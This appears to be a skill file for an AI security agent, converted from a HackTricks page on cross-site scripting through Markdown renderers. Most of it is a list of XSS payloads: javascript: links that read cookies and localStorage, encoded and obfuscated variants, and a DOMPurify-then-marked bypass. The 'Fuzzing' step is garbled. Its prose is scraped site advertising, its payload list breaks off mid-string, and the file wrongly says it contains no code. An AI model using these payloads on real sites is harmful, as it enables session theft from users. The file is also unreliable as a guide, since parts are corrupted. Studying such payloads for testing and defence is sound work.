---
id: challenge-xss-in-markdown-46fd84
name: XSS in Markdown
description: The most common way to get XSS in markdown is to inject common HTML tags that execute javascript, because several makdown interpreters will also accept HTML You can find more examples in the main XSS page of hacktricks.
category: web
triggers: [xss in markdown, xss, unknown, markdown]
tools: []
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-578af30ac3af
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# XSS in Markdown

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-578af30ac3af.json` (`TECH-802116F253827B70`)
**Source validation:** `imported`

## When to use

- XSS in Markdown
- xss
- Unknown

## Steps

### 1. HTML tags

The most common way to get XSS in markdown is to inject common HTML tags that execute javascript, because several makdown interpreters will also accept HTML You can find more examples in the main XSS page of hacktricks. Documented artifact: alert(1)

### 2. Javascript links

If HTML tags aren't an option you could always try to play with markdown syntax:

**Expected:** [a](javascript:prompt(document.cookie)) [Basic](javascript:alert('Basic')) [Local Storage](javascript:alert(JSON.stringify(localStorage))) [CaseInsensitive](JaVaScRiPt:alert('CaseInsensitive')) [URL](javascript://www.google.com%0Aalert('URL')) [In Quotes]('javascript:alert("InQuotes")') [a](j a v a s c r i p t:prompt(document.cookie)) [a](data:text/html;base64,PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4K) [a](javascript:window.onerror=alert;throw%201)

### 3. HTML Sanitiser Markdown Bypass

The following code is sanitising HTML input and then passing it to the markdown parser, then, XSS can be triggered abusing miss-interpretations between Markdown and DOMPurify&#x20; Payloads example: Documented artifact: const qs = new URLSearchParams(location.search); if (qs.get("content")?.length > 0) { document.body.innerHTML = marked.parse(DOMPurify.sanitize(qs.get("content"))); }

**Expected:** ----------------------------------------------- ">yep ------------------------------------------------ [x](y '')"> ---------------------------------------------- [](#'>) ---------------------------------------------- `">

### 4. Fuzzing

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Do you work in a cybersecurity company? Do you want to see your company advertised in HackTricks? or do you want to have access to the latest version of the PEASS or download HackTricks in PDF? Check the SUBSCRIPTION PLANS! Discover The PEASS Family, our collection of exclusive NFTs Get the official PEASS & HackTricks swag Join the 💬 Discord group or the telegram group or follow me on Twitter 🐦@carlospolopm. Share

**Expected:** [a](javascript:prompt(document.cookie)) [a](j a v a s c r i p t:prompt(document.cookie)) )\ \ [a](data:text/html;base64,PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4K) [a](&#x6A&#x61&#x76&#x61&#x73&#x63&#x72&#x69&#x70&#x74&#x3A&#x61&#x6C&#x65&#x72&#x74&#x28&#x27&#x58&#x53&#x53&#x27&#x29) \ [citelol]: (javascript:prompt(document.cookie)) [notmalicious](javascript:window.onerror=alert;throw%20document.cookie) [test](javascript://%0d%0aprompt(1)) [test](javascript://%0d%0apromp

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
